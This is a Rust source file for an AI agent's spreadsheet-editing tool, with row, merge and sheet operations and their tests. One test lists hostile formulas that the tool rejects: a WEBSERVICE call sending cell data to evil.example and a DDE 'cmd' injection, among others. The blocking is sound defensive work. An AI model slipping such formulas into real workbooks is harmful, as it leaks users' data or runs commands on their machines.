                for (j, cv) in row.iter().enumerate() {
                    let (col, r) = (1 + j as u32, first_new + i as u32);
                    if let Some(s) = above.get(&col) {
                        let ws = b.ws(si)?;
                        cell_mut(ws, col, r).set_attr("s", s);
                    }
                    write_cell(b, si, col, r, cv)?;
                }
            }
            let new_last = first_new + rows.len() as u32 - 1;
            // Excel Tables that ended at the old last row grow with the data
            let mut grown = Vec::new();
            for tp in b.sheet_links(si, "table") {
                if let Some(mut t) = b.pkg.xml(&tp)? {
                    let Some((c1, r1, c2, r2)) = t.root.attr("ref").and_then(parse_range) else { continue };
                    if r2 != old_last || t.root.attr("totalsRowCount").map(|x| x != "0").unwrap_or(false) {
                        continue;
                    }
                    let nr = range_name(c1, r1, c2, new_last);
                    t.root.set_attr("ref", &nr);
                    if let Some(af) = t.root.child_mut("autoFilter") {
                        af.set_attr("ref", &nr);
                    }
                    grown.push(t.root.attr("displayName").unwrap_or("table").to_string());
                    b.pkg.set(&tp, xmldom::to_string(&t).into_bytes());
                }
            }
            let ws = &b.sheets[si].doc.as_ref().unwrap().root;
            if ws.has("drawing") {
                b.notes.push(format!("{} has a chart/picture: charts keep their old data range, so extend them in Excel if they should include the new rows.", b.sheets[si].name));
            }
            Ok(format!(
                "{}: added {} row(s) at rows {}-{}{}",
                b.sheets[si].name, rows.len(), first_new, new_last,
                if grown.is_empty() { String::new() } else { format!(" (table {} extended)", grown.join(", ")) }
            ))
        }
        "insert_rows" | "delete_rows" => {
            let si = b.sheet_index(arg_sheet(op))?;
            b.load(si)?;
            if let Some(why) = has_structure_that_blocks_row_moves(b, si) {
                return Err(format!("{}, so rows can't be inserted/deleted safely here (its data ranges would point at the wrong rows). Use append_rows, or do it in Excel.", why));
            }
            let at = op.get(if name == "insert_rows" { "before" } else { "from" }).and_then(|v| v.as_u64())
                .ok_or(if name == "insert_rows" { "'before' (row number) is required" } else { "'from' (first row to delete) is required" })? as u32;
            let n = op.get("count").and_then(|v| v.as_u64()).unwrap_or(1) as u32;
            if at == 0 || at > MAX_ROW || n == 0 || n > 10_000 {
                return Err("row numbers start at 1; count must be 1-10,000".into());
            }
            let s = if name == "insert_rows" { Shift::Insert { at, n } } else { Shift::Delete { from: at, n } };
            move_rows(b, si, s)?;
            // like Excel ("Format Same As Above"): new rows take the cell formats of the row above
            let mut copied = false;
            if name == "insert_rows" && at > 1 {
                let ws = b.ws(si)?;
                let styles: Vec<(u32, String)> = ws.child("sheetData")
                    .and_then(|sd| sd.children("row").find(|r| r.attr("r").and_then(|x| x.parse::<u32>().ok()) == Some(at - 1)))
                    .map(|r| r.children("c").filter_map(|c| Some((parse_cell(c.attr("r")?)?.0, c.attr("s")?.to_string()))).filter(|(_, s)| s != "0").collect())
                    .unwrap_or_default();
                for r in at..at + n {
                    for (col, st) in &styles {
                        cell_mut(ws, *col, r).set_attr("s", st);
                        copied = true;
                    }
                }
            }
            Ok(if name == "insert_rows" {
                format!(
                    "{}: inserted {} empty row(s) before row {} (formulas, merges and ranges moved{}). A SUM that ended just above row {} does NOT include the new row(s): check totals",
                    b.sheets[si].name, n, at, if copied { "; formats copied from the row above" } else { "" }, at
                )
            } else {
                format!("{}: deleted rows {}-{} (formulas pointing at them now show #REF!)", b.sheets[si].name, at, at + n - 1)
            })
        }
        "merge" | "unmerge" => {
            let si = b.sheet_index(arg_sheet(op))?;
            let (c1, r1, c2, r2) = need_range(op, "range")?;
            let rname = range_name(c1, r1, c2, r2);
            let ws = b.ws(si)?;
            if name == "merge" {
                if c1 == c2 && r1 == r2 {
                    return Err("merge needs at least two cells".into());
                }
                let m = ensure_child(ws, "mergeCells", WS_ORDER);
                let overlaps = m.children("mergeCell").any(|e| e.attr("ref").and_then(parse_range).map(|(a, b2, c, d)| !(c < c1 || a > c2 || d < r1 || b2 > r2)).unwrap_or(false));
                if overlaps {
                    return Err(format!("{} overlaps an existing merged area; unmerge it first", rname));
                }
                m.kids.push(Node::El(El::new("mergeCell").a("ref", &rname)));
                let n = m.elems().count();
                m.set_attr("count", &n.to_string());
            } else {
                let Some(m) = ws.child_mut("mergeCells") else { return Err(format!("{} is not merged", rname)) };
                let before = m.elems().count();
                m.kids.retain(|n| !matches!(n, Node::El(e) if e.attr("ref").and_then(parse_range) == Some((c1, r1, c2, r2))));
                let n = m.elems().count();
                if n == before {
                    return Err(format!("{} is not a merged area (give its exact range)", rname));
                }
                m.set_attr("count", &n.to_string());
                if n == 0 { ws.remove_children("mergeCells"); }
            }
            Ok(format!("{}: {}d {}", b.sheets[si].name, name, rname))
        }
        "add_sheet" => {
            let nm = valid_sheet_name(op.get("name").and_then(|v| v.as_str()).ok_or("'name' is required")?, b, None)?;
            let dir = dir_of(&b.wb_path);
            let mut k = b.sheets.len() + 1;
            let path = loop {
                let p = format!("{}worksheets/sheet{}.xml", dir, k);
                if !b.pkg.has(&p) { break p; }
                k += 1;
            };
            let xml = format!("<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?>\r\n<worksheet xmlns=\"{}\" xmlns:r=\"{}\"><dimension ref=\"A1\"/><sheetViews><sheetView workbookViewId=\"0\"/></sheetViews><sheetFormatPr defaultRowHeight=\"15\"/><sheetData/><pageMargins left=\"0.7\" right=\"0.7\" top=\"0.75\" bottom=\"0.75\" header=\"0.3\" footer=\"0.3\"/></worksheet>", SS_NS, R_NS);
            b.pkg.set(&path, xml.into_bytes());
            b.ensure_override(&path, "application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml");
            let target = path.strip_prefix(&dir).unwrap_or(&path).to_string();
            let rid = b.add_rel("worksheet", &target);
            let sheets_el = ensure_child(&mut b.wb.root, "sheets", WB_ORDER);
            let sid = sheets_el.children("sheet").filter_map(|s| s.attr("sheetId")?.parse::<u32>().ok()).max().unwrap_or(0) + 1;
            let el = El::new("sheet").a("name", &nm).a("sheetId", &sid.to_string()).a("r:id", &rid);
            let pos = match op.get("after").and_then(|v| v.as_str()) {
                Some(after) => {
                    let ai = b.sheets.iter().position(|s| s.name.eq_ignore_ascii_case(after)).ok_or_else(|| format!("no sheet named '{}'", after))?;
                    let sheets_el = b.wb.root.child_mut("sheets").unwrap();
                    let kid = sheets_el.kids.iter().position(|n| matches!(n, Node::El(e) if e.attr("name").map(|x| x.eq_ignore_ascii_case(&b.sheets[ai].name)).unwrap_or(false))).unwrap();
                    sheets_el.kids.insert(kid + 1, Node::El(el));
                    ai + 1
                }
                None => {
                    b.wb.root.child_mut("sheets").unwrap().kids.push(Node::El(el));
                    b.sheets.len()
                }
            };
            if b.wb.root.attr("xmlns:r").is_none() {
                b.wb.root.set_attr("xmlns:r", R_NS);
            }
            b.dirty_wb = true;
            b.sheets.insert(pos, Sheet { name: nm.clone(), path, doc: None, dirty: false });
            Ok(format!("added sheet '{}'", nm))
        }
        "rename_sheet" => {
            let si = b.sheet_index(Some(arg_sheet(op).ok_or("'sheet' (current name) is required")?))?;
            let old = b.sheets[si].name.clone();
            let new = valid_sheet_name(op.get("new_name").and_then(|v| v.as_str()).ok_or("'new_name' is required")?, b, Some(si))?;
            if let Some(ss) = b.wb.root.child_mut("sheets") {
                for s in ss.elems_mut() {
                    if s.attr("name") == Some(old.as_str()) {
                        s.set_attr("name", &new);
                    }
                }
            }
            if let Some(dn) = b.wb.root.child_mut("definedNames") {
                for d in dn.elems_mut() {
                    let t = el_text(d);
                    set_text(d, &rename_in_formula(&t, &old, &new));
                }
            }
            b.dirty_wb = true;
            for i in 0..b.sheets.len() {
                b.load(i)?;
                let mut changed = false;
                if let Some(sd) = b.sheets[i].doc.as_mut().and_then(|d| d.root.child_mut("sheetData")) {
                    for row in sd.elems_mut().filter(|e| e.name == "row") {
                        for c in row.elems_mut().filter(|e| e.name == "c") {
                            if let Some(f) = c.child_mut("f") {
                                let t = el_text(f);
                                let nt = rename_in_formula(&t, &old, &new);
                                if nt != t {
                                    set_text(f, &nt);
                                    changed = true;
                                }
                            }
                        }
                    }
                }
                if changed {
                    b.sheets[i].dirty = true;
                }
            }
            let (o2, n2) = (old.clone(), new.clone());
            rewrite_charts_and_pivots(b, |f| rename_in_formula(f, &o2, &n2), |_, _| None)?;
            // pivot caches name the sheet in an attribute
            for name in b.pkg.names() {
                if name.to_lowercase().contains("pivotcachedefinition") && name.ends_with(".xml") {
                    if let Some(mut d) = b.pkg.xml(&name)? {
                        if let Some(src) = d.root.child_mut("cacheSource").and_then(|c| c.child_mut("worksheetSource")) {
                            if src.attr("sheet").map(|x| x.eq_ignore_ascii_case(&old)).unwrap_or(false) {
                                src.set_attr("sheet", &new);
                                b.pkg.set(&name, xmldom::to_string(&d).into_bytes());
                            }
                        }
                    }
                }
            }
            b.sheets[si].name = new.clone();
            Ok(format!("renamed sheet '{}' to '{}' (formulas and charts updated)", old, new))
        }
        other => Err(format!(
            "unknown op '{}' (use set_cells, format, column_width, freeze, append_rows, insert_rows, delete_rows, merge, unmerge, add_sheet, rename_sheet)",
            other
        )),
    }
}

/// Set widths in <cols>, splitting existing <col min max> ranges that overlap.
fn set_col_widths(ws: &mut El, widths: &[(u32, f64)]) {
    let mut cols: Vec<El> = ws.child("cols").map(|c| c.children("col").cloned().collect()).unwrap_or_default();
    for &(col, w) in widths {
        let mut next = Vec::new();
        let mut done = false;
        for c in cols {
            let a: u32 = c.attr("min").and_then(|x| x.parse().ok()).unwrap_or(0);
            let z: u32 = c.attr("max").and_then(|x| x.parse().ok()).unwrap_or(0);
            if col < a || col > z {
                next.push(c);
                continue;
            }
            if a < col {
                let mut left = c.clone();
                left.set_attr("max", &(col - 1).to_string());
                next.push(left);
            }
            let mut mid = c.clone();
            mid.set_attr("min", &col.to_string());
            mid.set_attr("max", &col.to_string());
            mid.set_attr("width", &w.to_string());
            mid.set_attr("customWidth", "1");
            next.push(mid);
            if col < z {
                let mut right = c.clone();
                right.set_attr("min", &(col + 1).to_string());
                next.push(right);
            }
            done = true;
        }
        if !done {
            next.push(El::new("col").a("min", &col.to_string()).a("max", &col.to_string()).a("width", &w.to_string()).a("customWidth", "1"));
        }
        next.sort_by_key(|c| c.attr("min").and_then(|x| x.parse::<u32>().ok()).unwrap_or(0));
        cols = next;
    }
    let mut el = El::new("cols");
    for c in cols {
        el.kids.push(Node::El(c));
    }
    set_ordered(ws, el, WS_ORDER);
}

// ================================================================ public tool

pub fn edit_xlsx(ws: &Workspace, rel: &str, ops: &Value, fingerprint: Option<&str>) -> Result<Value, String> {
    let path = ws.resolve(rel)?;
    let ext = path.extension().and_then(|e| e.to_str()).unwrap_or("").to_lowercase();
    match ext.as_str() {
        "xlsx" => {}
        "xlsm" => return Err("macro-enabled .xlsm files are not edited by the agent (macros are code)".into()),
        "xls" => return Err("old .xls files can't be edited; save it as .xlsx first".into()),
        _ => return Err("relative_path must end with .xlsx".into()),
    }
    let meta = std::fs::metadata(&path).map_err(|_| format!("'{}' does not exist", rel))?;
    if meta.len() > MAX_FILE_BYTES {
        return Err("the workbook is too large (max 50 MB)".into());
    }
    let bytes = std::fs::read(&path).map_err(|e| format!("Failed to read the workbook: {}", e))?;
    let fp = fingerprint_of(&bytes);
    if let Some(f) = fingerprint.map(|f| f.trim()).filter(|f| !f.is_empty()) {
        if f != fp {
            return Err(format!("STALE: {} changed since you read it (fingerprint {} ≠ {}). Call read_spreadsheet again.", rel, f, fp));
        }
    }
    let ops = ops.as_array().ok_or("'operations' must be an array")?;
    if ops.is_empty() || ops.len() > MAX_OPS {
        return Err(format!("give 1 to {} operations", MAX_OPS));
    }
    let mut b = Book::from_bytes(&bytes)?;
    let mut changes = Vec::new();
    for (i, op) in ops.iter().enumerate() {
        let n = op.get("op").and_then(|v| v.as_str()).unwrap_or("?");
        changes.push(apply_op(&mut b, op).map_err(|e| format!("Operation {} ({}) failed: {}. Nothing was saved.", i + 1, n, e))?);
    }
    let notes = b.notes.clone();
    let out = b.to_bytes()?;
    let check = Book::from_bytes(&out).map_err(|e| format!("internal error, the edited workbook didn't re-open ({}); nothing was saved", e))?;
    let sheets: Vec<String> = check.sheets.iter().map(|s| s.name.clone()).collect();
    write_atomic(&path, &out)?;
    Ok(json!({
        "ok": true,
        "path": rel,
        "changes": changes,
        "sheets": sheets,
        "fingerprint": fingerprint_of(&out),
        "notes": notes,
        "note": "Formulas recalculate when the file is opened in Excel; read_spreadsheet shows a new formula's text until then.",
    }))
}

// ================================================================ tests

#[cfg(test)]
mod tests {
    use super::*;

    fn tmp_ws(tag: &str) -> (Workspace, std::path::PathBuf) {
        let dir = std::env::temp_dir().join(format!("aicw_xlsx_{}_{}", tag, std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        (Workspace::new(dir.to_str().unwrap()).unwrap(), dir)
    }

    /// A workbook made by rust_xlsxwriter (a real Excel writer): styles, a formula,
    /// a merge, and a CHART that refers to the data, plus a second sheet.
    fn rich_book(path: &Path) {
        use rust_xlsxwriter::{Chart, ChartType, Format, Formula, Workbook};
        let mut wb = Workbook::new();
        let bold = Format::new().set_bold();
        let ws = wb.add_worksheet();
        ws.set_name("Sales").unwrap();
        ws.write_string_with_format(0, 0, "Month", &bold).unwrap();
        ws.write_string_with_format(0, 1, "Sales", &bold).unwrap();
        for (i, (m, v)) in [("Jan", 100.0), ("Feb", 120.0), ("Mar", 140.0)].iter().enumerate() {
            ws.write_string(i as u32 + 1, 0, *m).unwrap();
            ws.write_number(i as u32 + 1, 1, *v).unwrap();
        }
        ws.write_string(4, 0, "Total").unwrap();
        ws.write_formula(4, 1, Formula::new("=SUM(B2:B4)")).unwrap();
        ws.merge_range(0, 3, 0, 4, "Notes", &Format::new()).unwrap();
        let mut ch = Chart::new(ChartType::Column);
        ch.add_series().set_categories("Sales!$A$2:$A$4").set_values("Sales!$B$2:$B$4");
        ws.insert_chart(6, 3, &ch).unwrap();
        let s2 = wb.add_worksheet();
        s2.set_name("Summary").unwrap();
        s2.write_string(0, 0, "Grand total").unwrap();
        s2.write_formula(0, 1, Formula::new("=Sales!B5*2")).unwrap();
        let s3 = wb.add_worksheet();
        s3.set_name("Data").unwrap();
        for r in 0..6u32 {
            s3.write_number(r, 0, r as f64 + 1.0).unwrap();
        }
        s3.write_formula(6, 0, Formula::new("=SUM(A1:A6)")).unwrap();
        s3.write_formula(6, 1, Formula::new("=A3+A5")).unwrap();
        s3.merge_range(1, 2, 2, 3, "m", &Format::new()).unwrap();
        wb.save(path).unwrap();
    }

    fn part(path: &Path, name: &str) -> String {
        let p = Package::from_bytes(&std::fs::read(path).unwrap()).unwrap();
        String::from_utf8(p.get(name).unwrap().clone()).unwrap()
    }

    #[test]
    fn xlsx_refs_and_formula_shifting() {
        assert_eq!(parse_cell("$AB$12"), Some((28, 12)));
        assert_eq!(num_to_col(16384), "XFD");
        assert_eq!(parse_range("C5:A1"), Some((1, 1, 3, 5)));
        let ins = Shift::Insert { at: 3, n: 2 };
        assert_eq!(shift_formula("SUM(B2:B4)+B1*$C$5+LOG10(A9)", "S", true, ins), "SUM(B2:B6)+B1*$C$7+LOG10(A11)");
        // only refs to the target sheet move; strings are left alone
        assert_eq!(shift_formula("Other!B4+'My Sheet'!B4&\"B4\"", "My Sheet", false, ins), "Other!B4+'My Sheet'!B6&\"B4\"");
        let del = Shift::Delete { from: 3, n: 2 };
        assert_eq!(shift_formula("SUM(A1:A6)+A3+A6", "S", true, del), "SUM(A1:A4)+#REF!+A4");
        assert_eq!(shift_sqref("A3:B4 C1:C9", del), "C1:C7");
        assert_eq!(rename_in_formula("Sales!B5*2+Sales2!A1", "Sales", "Q4 Sales"), "'Q4 Sales'!B5*2+Sales2!A1");
        assert_eq!(date_serial("2026-11-27"), Some(46353.0));
    }

    #[test]
    fn xlsx_formula_rules_block_injection_and_exfiltration() {
        assert_eq!(check_formula("=SUM(B2:B4)").unwrap(), "SUM(B2:B4)");
        assert!(check_formula("SUM(Table1[Sales])").is_ok());
        for bad in [
            "=WEBSERVICE(\"http://evil.example/?\"&A1)",
            "=HYPERLINK(\"x\",A1)",
            "=IMAGE(A1)",
            "=cmd|' /C calc'!A0",
            "=[budget.xlsx]Sheet1!A1",
            "=\"see www.x.com\"",
        ] {
            assert!(check_formula(bad).is_err(), "{} should be refused", bad);
        }
    }

    #[test]
    fn xlsx_edit_keeps_chart_and_writes_values_styles_formulas() {
        let (ws, dir) = tmp_ws("edit");
        let f = dir.join("book.xlsx");
        rich_book(&f);
        let before_chart = part(&f, "xl/charts/chart1.xml");
        let r = edit_xlsx(&ws, "book.xlsx", &json!([
            {"op": "set_cells", "sheet": "Sales", "cells": {"B3": 125, "A6": "=1+1 stays text", "B6": {"date": "2026-11-29"}, "C2": {"date": "2026-11-27"}, "C3": true, "C4": {"formula": "=B4*2"}}},
            {"op": "format", "sheet": "Sales", "range": "B2:B5", "number_format": "currency_pkr", "fill": "light yellow", "bold": true},
            {"op": "column_width", "sheet": "Sales", "columns": "A", "width": "auto"},
            {"op": "freeze", "sheet": "Sales", "rows": 1},
            {"op": "append_rows", "sheet": "Sales", "rows": [["Apr", 160]]},
            {"op": "add_sheet", "name": "Q4 Notes", "after": "Sales"},
            {"op": "set_cells", "sheet": "Q4 Notes", "start": "A1", "values": [["Note", "Value"], ["ok", 1.5]]}
        ]), None).unwrap();
        assert_eq!(r["sheets"], json!(["Sales", "Q4 Notes", "Summary", "Data"]), "{}", r);
        // the chart part is byte-identical and still linked
        assert_eq!(part(&f, "xl/charts/chart1.xml"), before_chart);
        // an independent reader sees the values
        use calamine::{open_workbook, Data, Reader, Xlsx};
        let mut wb: Xlsx<_> = open_workbook(&f).unwrap();
        let rg = wb.worksheet_range("Sales").unwrap();
        assert_eq!(rg.get_value((2, 1)), Some(&Data::Float(125.0)));
        assert_eq!(rg.get_value((5, 0)), Some(&Data::String("=1+1 stays text".into())));
        assert_eq!(rg.get_value((6, 0)), Some(&Data::String("Apr".into())));
        assert!(matches!(rg.get_value((1, 2)), Some(Data::DateTime(_))), "date cell: {:?}", rg.get_value((1, 2)));
        let forms = wb.worksheet_formula("Sales").unwrap();
        assert!(forms.used_cells().any(|(_, _, f)| f == "B4*2"));
        let notes = wb.worksheet_range("Q4 Notes").unwrap();
        assert_eq!(notes.get_value((1, 1)), Some(&Data::Float(1.5)));
        // styles: a Rs format was added and the row added below copied the row above's style
        let styles = part(&f, "xl/styles.xml");
        assert!(styles.contains("formatCode=\"&quot;Rs&quot; #,##0\""), "{}", styles);
        let sheet = part(&f, "xl/worksheets/sheet1.xml");
        assert!(sheet.contains("state=\"frozen\"") && sheet.contains("<cols>"));
        assert!(part(&f, "xl/workbook.xml").contains("fullCalcOnLoad=\"1\""));
        // the appended row's B cell got the column's usual Rs style, not the one-off date style of B6 above it
        let s_b5 = sheet.split("<c r=\"B5\"").nth(1).and_then(|t| t.split("s=\"").nth(1)).map(|t| t.split('"').next().unwrap().to_string());
        let s_b7 = sheet.split("<c r=\"B7\"").nth(1).and_then(|t| t.split("s=\"").nth(1)).map(|t| t.split('"').next().unwrap().to_string());
        assert!(s_b5.is_some() && s_b5 == s_b7, "B7 style {:?} should match B5 {:?}", s_b7, s_b5);
        let _ = std::fs::remove_dir_all(dir);
    }

    #[test]
        fn xlsx_insert_rows_copies_formats_from_row_above() {
        let (ws, dir) = tmp_ws("insfmt");
        crate::tools::office_docs::create_xlsx(&ws, "budget.xlsx", &json!({
            "headers": ["Item", "Cost"], "rows": [["Rent", 50000], ["Food", 20000], ["Total", {"formula": "SUM(B2:B3)"}]],
            "number_formats": {"B": "currency_pkr"}
        })).unwrap();
        let f = dir.join("budget.xlsx");
        let r = edit_xlsx(&ws, "budget.xlsx", &json!([
            {"op": "insert_rows", "before": 4},
            {"op": "set_cells", "cells": {"A4": "Internet", "B4": 3000}}
        ]), None).unwrap();
        assert!(r["changes"][0].as_str().unwrap().contains("check totals"), "{}", r);
        let x = part(&f, "xl/worksheets/sheet1.xml");
        let style = |cell: &str| x.split(&format!("r=\"{}\"", cell)).nth(1).and_then(|t| t.split("s=\"").nth(1)).map(|t| t.split('"').next().unwrap().to_string());
        assert!(style("B3").is_some() && style("B4") == style("B3"), "new B4 takes B3's money format: {}", x);
        assert!(x.contains("<f>SUM(B2:B3)</f>"), "a SUM ending just above the insert is not widened (same as Excel): {}", x);
        let _ = std::fs::remove_dir_all(dir);
    }

    #[test]
    fn xlsx_rows_rename_and_refusals() {
        let (ws, dir) = tmp_ws("rows");
        let f = dir.join("book.xlsx");
        rich_book(&f);
        // the Sales sheet has a chart: inserting rows there is refused, nothing saved
        let before = std::fs::read(&f).unwrap();
        let e = edit_xlsx(&ws, "book.xlsx", &json!([{"op": "set_cells", "cells": {"A1": "x"}}, {"op": "insert_rows", "sheet": "Sales", "before": 2}]), None).unwrap_err();
        assert!(e.contains("chart") && e.contains("Nothing was saved"), "{}", e);
        assert_eq!(std::fs::read(&f).unwrap(), before);
        // on Data (no chart): insert then delete, formulas and merges follow
        edit_xlsx(&ws, "book.xlsx", &json!([
            {"op": "insert_rows", "sheet": "Data", "before": 3, "count": 2},
            {"op": "rename_sheet", "sheet": "Sales", "new_name": "Sales 2026"}
        ]), None).unwrap();
        let data = part(&f, "xl/worksheets/sheet3.xml");
        assert!(data.contains("<f>SUM(A1:A8)</f>") && data.contains("<f>A5+A7</f>"), "{}", data);
        assert!(data.contains("ref=\"C2:D5\""), "merge grew over the inserted rows: {}", data);
        // rename: formulas on other sheets and the chart follow the new name
        assert!(part(&f, "xl/worksheets/sheet2.xml").contains("<f>'Sales 2026'!B5*2</f>"));
        assert!(part(&f, "xl/charts/chart1.xml").contains("'Sales 2026'!$B$2:$B$4"));
        let fp = fingerprint_of(&std::fs::read(&f).unwrap());
        edit_xlsx(&ws, "book.xlsx", &json!([{"op": "delete_rows", "sheet": "Data", "from": 3, "count": 2}]), Some(&fp)).unwrap();
        assert!(part(&f, "xl/worksheets/sheet3.xml").contains("<f>SUM(A1:A6)</f>"));
        // stale fingerprint, bad sheet names, macro files, path escape
        assert!(edit_xlsx(&ws, "book.xlsx", &json!([{"op": "freeze", "rows": 1}]), Some(&fp)).unwrap_err().starts_with("STALE"));
        assert!(edit_xlsx(&ws, "book.xlsx", &json!([{"op": "add_sheet", "name": "Data"}]), None).unwrap_err().contains("already exists"));
        assert!(edit_xlsx(&ws, "book.xlsx", &json!([{"op": "add_sheet", "name": "a/b"}]), None).is_err());
        assert!(edit_xlsx(&ws, "x.xlsm", &json!([]), None).unwrap_err().contains("macro"));
        assert!(edit_xlsx(&ws, "../book.xlsx", &json!([{"op": "freeze"}]), None).is_err());
        let e = edit_xlsx(&ws, "book.xlsx", &json!([{"op": "set_cells", "cells": {"A1": {"formula": "WEBSERVICE(\"http://x.y\")"}}}]), None).unwrap_err();
        assert!(e.contains("web address") || e.contains("WEBSERVICE"), "{}", e);
        let _ = std::fs::remove_dir_all(dir);
    }
}

